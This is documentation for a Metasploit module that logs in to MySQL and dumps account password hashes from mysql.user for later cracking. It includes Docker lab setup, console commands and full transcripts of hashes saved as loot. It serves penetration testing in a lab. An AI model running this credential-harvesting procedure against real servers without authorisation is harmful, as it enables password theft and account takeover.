## Vulnerable Application

This module logs in to a MySQL server, reads the usernames and password hashes from the `mysql.user` table, and stores them as
credentials for later cracking. It does not exploit a vulnerability: it needs valid credentials for an account with the `SELECT`
privilege on `mysql.user`, such as `root`, or an existing MySQL session.

The hashes are read from the `authentication_string` column on versions later than 5.6, and from the `password` column on older versions.

The module has been tested against the following versions:

* MySQL 5.7.44
* MySQL 8.4.13

### Setup

A test environment can be started with Docker:

```
docker run --detach --name mysql57 --publish 127.0.0.1:3306:3306 --env MYSQL_ROOT_PASSWORD=labroot57 mysql:5.7
```

Once the server is ready, create another user to have more than the default accounts:

```
docker exec mysql57 mysql -uroot -plabroot57 -e "CREATE USER 'alice'@'%' IDENTIFIED BY 'password123'"
```

Use the `mysql:8.4` image to test with a newer version.

## Verification Steps

1. Install the application
1. Start msfconsole, with a database connected to store the credentials
1. Do: `use auxiliary/scanner/mysql/mysql_hashdump`
1. Do: `set RHOSTS [ip]`
1. Do: `set USERNAME [username]`
1. Do: `set PASSWORD [password]`
1. Do: `run`
1. You should see the username and hash of each account
1. Do: `creds`
1. You should see the hashes in the stored credentials

## Options

### USERNAME

The username to log in with. The account needs to be able to read the `mysql.user` table.

### PASSWORD

The password for the specified username.

## Scenarios

### MySQL 5.7.44 on Docker

```
resource (/tmp/r57.rc)> use auxiliary/scanner/mysql/mysql_hashdump
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
resource (/tmp/r57.rc)> set RHOSTS msflab-my57
RHOSTS => msflab-my57
resource (/tmp/r57.rc)> set USERNAME root
USERNAME => root
resource (/tmp/r57.rc)> set PASSWORD labroot57
PASSWORD => labroot57
resource (/tmp/r57.rc)> run
[+] 172.18.0.3:3306 - Saving HashString as Loot: root:*4143C06A1D7D2375B70B3162CAB2B89FBDAAB5C1
[+] 172.18.0.3:3306 - Saving HashString as Loot: mysql.session:*THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE
[+] 172.18.0.3:3306 - Saving HashString as Loot: mysql.sys:*THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE
[+] 172.18.0.3:3306 - Saving HashString as Loot: root:*4143C06A1D7D2375B70B3162CAB2B89FBDAAB5C1
[+] 172.18.0.3:3306 - Saving HashString as Loot: alice:*A0F874BC7F54EE086FCE60A37CE7887D8B31086B
[*] msflab-my57:3306 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
resource (/tmp/r57.rc)> creds
Credentials
===========

id  host        origin      service           public         private                                    realm  private_type        JtR Format        cracked_password
--  ----        ------      -------           ------         -------                                    -----  ------------        ----------        ----------------
22  172.18.0.3  172.18.0.3  3306/tcp (mysql)  root           labroot57                                         Password
24  172.18.0.3  172.18.0.3  3306/tcp (mysql)  root           *4143C06A1D7D2375B70B3162CAB2B89FBDAAB5C1         Nonreplayable hash  mysql,mysql-sha1
26  172.18.0.3  172.18.0.3  3306/tcp (mysql)  mysql.session  *THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE         Nonreplayable hash  mysql,mysql-sha1
28  172.18.0.3  172.18.0.3  3306/tcp (mysql)  mysql.sys      *THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE         Nonreplayable hash  mysql,mysql-sha1
32  172.18.0.3  172.18.0.3  3306/tcp (mysql)  alice          *A0F874BC7F54EE086FCE60A37CE7887D8B31086B         Nonreplayable hash  mysql,mysql-sha1
```

### MySQL 5.7.44 on Docker, using a session

The module can use an existing MySQL session instead of making a new connection. Here the session is opened with
`auxiliary/scanner/mysql/mysql_login`, and then used by setting `SESSION`.

```
[*] New in Metasploit 6.4 - The CreateSession option within this module can open an interactive session
RHOSTS => msflab-my57
USERNAME => root
PASSWORD => labroot57
CreateSession => true
[+] 172.18.0.3:3306       - Found remote MySQL version 5.7.44
[+] 172.18.0.3:3306       - Success: 'root:labroot57'
[*] MySQL session 1 opened (172.18.0.5:44161 -> 172.18.0.3:3306) at 2026-12-26 16:32:58 +0000
[*] msflab-my57:3306      - Scanned 1 of 1 hosts (100% complete)
[*] msflab-my57:3306      - Bruteforce completed, 1 credential was successful.
[*] msflab-my57:3306      - 1 MySQL session was opened successfully.
[*] Auxiliary module execution completed

Active sessions
===============

  Id  Name  Type                Information                   Connection
  --  ----  ----                -----------                   ----------
  1         mysql x86_64/Linux  MySQL root @ 172.18.0.3:3306  172.18.0.5:44161 -> 172.18.0.3:3306 (172.18.0.3)

[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
SESSION => 1
[*] Using existing session 1
[+] Saving HashString as Loot: root:*4143C06A1D7D2375B70B3162CAB2B89FBDAAB5C1
[+] Saving HashString as Loot: mysql.session:*THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE
[+] Saving HashString as Loot: mysql.sys:*THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE
[+] Saving HashString as Loot: root:*4143C06A1D7D2375B70B3162CAB2B89FBDAAB5C1
[+] Saving HashString as Loot: alice:*A0F874BC7F54EE086FCE60A37CE7887D8B31086B
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

### MySQL 8.4.13 on Docker

Accounts use the `caching_sha2_password` plugin by default since MySQL 8.0. Those hashes start with `$A$005$`, followed by a 20-byte salt
that can contain non-printable characters. The salts are replaced with `[salt]` in the output below.

```
resource (/tmp/r84.rc)> use auxiliary/scanner/mysql/mysql_hashdump
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
resource (/tmp/r84.rc)> set RHOSTS msflab-my84
RHOSTS => msflab-my84
resource (/tmp/r84.rc)> set USERNAME root
USERNAME => root
resource (/tmp/r84.rc)> set PASSWORD labroot84
PASSWORD => labroot84
resource (/tmp/r84.rc)> run
[+] 172.18.0.4:3306 - Saving HashString as Loot: alice:$A$005$[salt]BaTMxgvWUfhWtvtBkKGNJqhegm6q86dCDYn/dL7sgg.
[+] 172.18.0.4:3306 - Saving HashString as Loot: bob:$A$005$[salt]3yml8KE8p8lGRusTFYcmC09jCzuNmGt0NPc/YHo3gv5
[+] 172.18.0.4:3306 - Saving HashString as Loot: root:$A$005$[salt]JF00A0d2C9/ZKWG6Hif6/nvfgZU7f8qbGr34hMnbSV4
[+] 172.18.0.4:3306 - Saving HashString as Loot: mysql.infoschema:$A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[+] 172.18.0.4:3306 - Saving HashString as Loot: mysql.session:$A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[+] 172.18.0.4:3306 - Saving HashString as Loot: mysql.sys:$A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[+] 172.18.0.4:3306 - Saving HashString as Loot: root:$A$005$[salt]gyFjKlKYkSfXd3LFUUR2DdK54DbUs8aDmEkPk.gE/i6
[*] msflab-my84:3306 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
resource (/tmp/r84.rc)> creds
Credentials
===========

id  host        origin      service           public            private                                                                 realm  private_type        JtR Format        cracked_password
--  ----        ------      -------           ------            -------                                                                 -----  ------------        ----------        ----------------
21  172.18.0.4  172.18.0.4  3306/tcp (mysql)  root              labroot84                                                                      Password
23  172.18.0.4  172.18.0.4  3306/tcp (mysql)  alice             $A$005$[salt]BaTMxgvWUfhWtvtBkKGNJqhegm6q86dCDYn/dL7sgg.         Nonreplayable hash  mysql,mysql-sha1
25  172.18.0.4  172.18.0.4  3306/tcp (mysql)  bob               $A$005$[salt]3yml8KE8p8lGRusTFYcmC09jCzuNmGt0NPc/YHo3gv5         Nonreplayable hash  mysql,mysql-sha1
27  172.18.0.4  172.18.0.4  3306/tcp (mysql)  root              $A$005$[salt]JF00A0d2C9/ZKWG6Hif6/nvfgZU7f8qbGr34hMnbSV4         Nonreplayable hash  mysql,mysql-sha1
29  172.18.0.4  172.18.0.4  3306/tcp (mysql)  mysql.infoschema  $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED         Nonreplayable hash  mysql,mysql-sha1
30  172.18.0.4  172.18.0.4  3306/tcp (mysql)  mysql.session     $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED         Nonreplayable hash  mysql,mysql-sha1
31  172.18.0.4  172.18.0.4  3306/tcp (mysql)  mysql.sys         $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED         Nonreplayable hash  mysql,mysql-sha1
33  172.18.0.4  172.18.0.4  3306/tcp (mysql)  root              $A$005$[salt]gyFjKlKYkSfXd3LFUUR2DdK54DbUs8aDmEkPk.gE/i6         Nonreplayable hash  mysql,mysql-sha1
```

### Account without access to mysql.user

The login works, but the hashes can't be read:

```
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
RHOSTS => msflab-my84
USERNAME => alice
PASSWORD => password123
[-] 172.18.0.4:3306 - MySQL Error: Mysql::ServerError::TableaccessDeniedError SELECT command denied to user 'alice'@'172.18.0.5' for table 'user'
[-] 172.18.0.4:3306 - There was an error reading the MySQL User Table
[*] msflab-my84:3306 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```
